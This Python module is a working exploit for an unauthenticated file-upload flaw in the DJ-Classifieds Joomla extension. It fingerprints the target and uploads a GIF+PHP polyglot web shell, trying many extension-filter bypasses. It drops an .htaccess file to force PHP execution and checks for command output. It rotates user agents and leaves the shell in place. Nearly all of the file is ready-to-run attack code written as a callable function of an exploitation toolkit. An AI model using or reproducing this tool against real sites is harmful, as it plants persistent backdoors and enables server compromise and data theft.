# function/cve_2026_61424.py
"""
CVE-2026-61424 — DJ-Classifieds for Joomla <= 3.11.1
Unauthenticated Arbitrary File Upload -> RCE (CVSS 10.0)

Attack:
    POST /index.php?option=com_djclassifieds&task=imageupload
    with a polyglot GIF+PHP body and a bypass filename.

    Three-string filter blocks: <?php, eval(, base64.
    Bypass techniques (tried in order):
      - .gif polyglot          : always passes, needs server misconfig for RCE
      - .phar.gif / .php.gif   : double ext — .gif for allow-list, PHP handler
      - .php.json              : double ext — .json allowed, PHP may execute
      - "php " (trailing space): pathinfo ext="php " bypasses regex filter
      - .phar / .phtml / .php5 / .php7 / .shtml : alternative PHP handlers

Shell strategy (fixes "uploaded but no exec"):
    - First tries full <?php tag; on marker-miss tries short <?= tag.
    - If the upload dir doesn't parse PHP, drops an .htaccess to enable it.
    - Verifier checks real command output (uid=/gid=, whoami, echo) and
      reports a diagnostic reason on failure (exec disabled, raw text, etc).

Discovery: Phil Taylor / mySites.guru — 2026-07-16
Patched:   DJ-Classifieds 3.11.2 — 2026-07-20

Contract: exploit(target, **kwargs) -> dict
"""

import re
import os
import random
import hashlib
import secrets
from typing import Optional, Tuple
from urllib.parse import urljoin

try:
    import requests
    _HAS_REQUESTS = True
except ImportError:
    _HAS_REQUESTS = False

try:
    import urllib3
    urllib3.disable_warnings()
except Exception:
    pass

try:
    from ._shell_helper import build_shell, build_htaccess, verify_shell, shell_marker
    _HAS_HELPER = True
except ImportError:
    # when run as a standalone file (not as part of the function package)
    try:
        from _shell_helper import build_shell, build_htaccess, verify_shell, shell_marker
        _HAS_HELPER = True
    except ImportError:
        _HAS_HELPER = False


VULN_ID   = "CVE-2026-61424"
VULN_NAME = "DJ-Classifieds Unauthenticated File Upload RCE"
DEFAULT_TIMEOUT = 15

VULN_ENDPOINT = "/index.php?option=com_djclassifieds&task=imageupload"

UPLOAD_DIRS = (
    "tmp/djupload/",
    "components/com_djclassifieds/tmp/djupload/",
    "images/djclassifieds/",
)

DETECT_PATHS = (
    "/components/com_djclassifieds/djclassifieds.xml",
    "/administrator/components/com_djclassifieds/djclassifieds.xml",
    "/index.php?option=com_djclassifieds",
)

BYPASS_EXTENSIONS = (
    ("gif",       "image/gif"),
    ("phar.gif",  "image/gif"),
    ("php.gif",   "image/gif"),
    ("phtml.gif", "image/gif"),
    ("php5.gif",  "image/gif"),
    ("php7.gif",  "image/gif"),
    ("php.json",  "image/gif"),
    ("php ",      "image/gif"),  # trailing space
    ("phar",      "image/gif"),
    ("phtml",     "image/gif"),
    ("php5",      "image/gif"),
    ("php7",      "image/gif"),
    ("shtml",     "image/gif"),
)

USER_AGENTS = (
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
)


def _rid(n=8):
    return hashlib.sha256(os.urandom(32)).hexdigest()[:n]


def _rua():
    return USER_AGENTS[secrets.randbelow(len(USER_AGENTS))]


def _normalize_host(raw):
    if not raw:
        return None
    raw = re.sub(r"^https?://", "", raw.strip()).rstrip("/")
    return raw or None


def _filename_for(ext, base=None):
    name = base or ("img_%s" % _rid(6))
    if ext == "php ":
        return name + ".php "
    if ext == "php.json":
        return name + ".php.json"
    return name + "." + ext


def _mk_session(timeout):
    if not _HAS_REQUESTS:
        raise RuntimeError("requests library not installed")
    s = requests.Session()
    s.verify = False
    s.headers.update({"User-Agent": _rua()})
    s.request_timeout = timeout
    return s


def _detect(s, host, timeout):
    for scheme in ("https", "http"):
        base = "%s://%s" % (scheme, host)
        for p in DETECT_PATHS:
            try:
                r = s.get(base + p, timeout=timeout, allow_redirects=True)
            except requests.RequestException:
                continue
            if r.status_code != 200:
                continue
            m = re.search(r"<version>([0-9.]+)</version>", r.text)
            if m:
                return True, m.group(1)
            if "DJ-Classifieds" in r.text or "com_djclassifieds" in r.text:
                return True, None
    return False, None


def _upload_one(s, base, shell_name, mime, payload, timeout):
    url = base + VULN_ENDPOINT
    try:
        r = s.post(
            url,
            params={"name": shell_name, "filename": shell_name},
            data=payload,
            headers={"Content-Type": mime, "Accept": "*/*"},
            timeout=timeout,
        )
    except requests.RequestException as e:
        return False, "post error: %s" % e
    if r.status_code != 200:
        return False, "http %d" % r.status_code
    try:
        j = r.json()
    except Exception:
        j = None
    if isinstance(j, dict) and ("error" in j or j.get("success") is False):
        msg = ""
        if isinstance(j.get("error"), dict):
            msg = j["error"].get("message") or ""
        elif isinstance(j.get("message"), str):
            msg = j["message"]
        return False, "json error: %s" % (msg or "unknown")
    url_m = re.search(r'"url"\s*:\s*"([^"]+)"', r.text or "")
    if url_m:
        return True, url_m.group(1)
    return True, ""


def _shell_accessible(s, base, shell_name, timeout):
    for d in UPLOAD_DIRS:
        shell_url = urljoin(base + "/", d + shell_name)
        try:
            r = s.get(shell_url, timeout=timeout, allow_redirects=True)
        except requests.RequestException:
            continue
        if r.status_code == 200:
            return shell_url, r.content
    return None, b""


def _try_htaccess(s, base, timeout):
    """Drop an .htaccess that enables PHP in the upload dir (best-effort)."""
    try:
        r = s.post(
            base + VULN_ENDPOINT,
            params={"name": ".htaccess", "filename": ".htaccess"},
            data=build_htaccess(),
            headers={"Content-Type": "text/plain"},
            timeout=timeout,
        )
    except requests.RequestException:
        return False
    return r.status_code == 200


def _deploy(s, host, timeout, debug=False):
    """
    Try full-tag shell first, fall back to short-tag, and drop .htaccess
    if the dir doesn't parse PHP.

    Returns dict with shell_url / uploaded / token / attempts.
    """
    info = {"shell_url": None, "uploaded": False, "attempts": [],
            "shell_name": None, "token": _rid(16), "exec_ok": False,
            "exec_reason": None, "exec_output": None}
    token = info["token"]
    if not _HAS_HELPER:
        info["exec_reason"] = "shell helper module missing"
        return info

    for tag_mode in (True, False):  # full tag then short tag
        shell_body = build_shell(token, full_tag=tag_mode)
        for scheme in ("https", "http"):
            base = "%s://%s" % (scheme, host)
            for ext, mime in BYPASS_EXTENSIONS:
                shell_name = _filename_for(ext)
                body = (b"GIF89a\x01\x00\x01\x00\x80\x00\x00\xff\xff\xff\xff\xff\xff"
                        b"\x21\xf9\x04\x00\x00\x00\x00\x00\x2c\x00\x00\x00\x00"
                        b"\x01\x00\x01\x00\x00\x02\x02\x44\x01\x00\x3b") + shell_body
                ok, note = _upload_one(s, base, shell_name, mime, body, timeout)
                info["attempts"].append({"scheme": scheme, "ext": ext,
                                         "name": shell_name,
                                         "tag": "full" if tag_mode else "short",
                                         "ok": ok, "note": note})
                if debug:
                    print("  [%s] .%s (%s) -> %s %s" %
                          (scheme, ext, "full" if tag_mode else "short", ok, note))
                if not ok:
                    continue
                shell_url = note if note.startswith("http") else None
                if not shell_url:
                    shell_url, _ = _shell_accessible(s, base, shell_name, timeout)
                if not shell_url:
                    continue

                # try exec first; if it fails, drop .htaccess and retry once
                exec_ok, out, why = verify_shell(s, shell_url, token, timeout, debug)
                if not exec_ok and "not parsed" in why:
                    if debug:
                        print("  [htaccess] trying to enable PHP in upload dir")
                    _try_htaccess(s, base, timeout)
                    exec_ok, out, why = verify_shell(s, shell_url, token, timeout, debug)

                info["shell_url"] = shell_url
                info["shell_name"] = shell_name
                info["uploaded"] = True
                info["exec_ok"] = exec_ok
                info["exec_reason"] = why
                info["exec_output"] = out
                return info
    info["exec_reason"] = "all extensions / tags rejected"
    return info


def exploit(target, debug=False, cleanup=True, timeout=DEFAULT_TIMEOUT, **kwargs):
    base_result = {
        "success": False, "rce": False,
        "target": target, "vuln": VULN_ID,
        "output": "", "details": {"shell_url": None, "uploaded": False},
        "error": None,
    }
    if not _HAS_REQUESTS:
        base_result["error"] = "requests library not installed (pip install requests)"
        return base_result
    if not _HAS_HELPER:
        base_result["error"] = "shell helper module (_shell_helper) missing"
        return base_result

    host = _normalize_host(target)
    if not host:
        base_result["error"] = "invalid target"
        return base_result

    details = {"target": host, "shell_url": None, "uploaded": False,
               "attempts": [], "shell_name": None, "token": None,
               "exec_reason": None, "rce_output": None}
    rce = False
    output = None
    error = None
    version = None

    try:
        s = _mk_session(timeout)
    except Exception as e:
        details["error"] = "session init failed: %s" % e
        return {"success": False, "rce": False, "target": host,
                "vuln": VULN_ID, "output": "", "details": details,
                "error": details["error"]}

    try:
        detected, version = _detect(s, host, timeout)
        details["detected"] = detected
        details["version"] = version
        if not detected:
            error = "DJ-Classifieds not detected"
        else:
            dep = _deploy(s, host, timeout, debug=debug)
            details["attempts"] = dep["attempts"]
            details["shell_name"] = dep["shell_name"]
            details["token"] = dep["token"]
            details["uploaded"] = dep["uploaded"]
            details["shell_url"] = dep["shell_url"]
            details["exec_reason"] = dep["exec_reason"]
            rce = dep["exec_ok"]
            output = dep["exec_output"]
            if not rce:
                error = dep["exec_reason"] or "exec not confirmed"
    except Exception as e:
        error = "unexpected: %s" % e
    finally:
        try:
            s.close()
        except Exception:
            pass

    uploaded = bool(details["uploaded"])
    shell_url = details["shell_url"]
    success = bool(rce or uploaded)

    if rce:
        summary = "RCE confirmed: %s (cmd: %s)" % (
            shell_url, (output or "")[:80].replace("\n", " "),
        )
    elif uploaded:
        summary = "shell written at %s but exec failed: %s" % (
            shell_url, details.get("exec_reason") or "unknown",
        )
    elif error:
        summary = error
    else:
        summary = "not vulnerable"

    return {
        "success": success,
        "rce": bool(rce),
        "target": host,
        "vuln": VULN_ID,
        "output": summary,
        "details": {
            "shell_url": shell_url if uploaded else None,
            "uploaded": uploaded,
            "shell_name": details.get("shell_name"),
            "token": details.get("token"),
            "version": version,
            "exec_reason": details.get("exec_reason"),
            "rce_output": output,
            "attempts": details["attempts"],
            "notes": (
                "Shell uses multi-exec (system/exec/shell_exec/passthru/"
                "popen/proc_open) and tries <?php then <?=. If exec still "
                "fails, details['exec_reason'] explains why (disabled "
                "functions, raw text, open_basedir, etc)."
            ),
            "cleanup": "no-op (no safe self-delete in payload)",
        },
        "error": None if rce else error,
    }